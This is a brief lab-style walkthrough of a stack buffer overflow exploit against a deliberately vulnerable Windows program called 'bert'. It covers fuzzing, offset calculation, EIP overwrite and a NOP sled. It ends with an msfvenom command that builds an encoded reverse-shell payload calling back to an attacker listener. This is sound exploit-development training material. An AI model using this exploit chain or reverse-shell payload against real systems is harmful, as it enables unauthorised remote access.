# Overview


## The Process
### Finding the vulnerability
After hosting the vulnerability bert, we will use nmap to scan the network to find the port to exploit bert.
(Nmap image)
### Finding the byte count
In this step, we will need to find the byte count that it takes to break the vulnerability
We are running a script called "fuzzer", and fuzzer will overload the buffer of bert with "A"'s to give us the number of bytes that it takes to break bert.
(Image)
### Finding the offset
Using the byte results from the script, we will use the following command to obtain the offset.
`msf-patter_offset -l 5900 -q +7433467`
### Overwriting EIP
Finding the offset will result in a number that can be used to multiply the "A" overflow without breaking the program.  
In this particular case, we will be using 1753
### Finding bad characters
`!mona find -s "\xff\xe4" -m bertdll.dll`
### Creating a breakpoint
After searching using moana for the bertdll we can see a number where we can create a breakpoint, a breakpoint will stop the program once this section is hit. 
### Changing the EIP
The breakpoint can be used to change the eip, in this case we had to make 4350153c into an EIP "\x3C\x15\x50\x43"
### Creating a nop sled and a reverse shell
`sled = "\x90" * 32`
followed with the result from the following command  
`msfvenom -p windows/shell_reverse_tcp LHOST=10.0.99.100 LPORT=8989 -e x86/shikata_ga_nai -b "\x00\x0a\x0d" -f python`
### Foothold achieved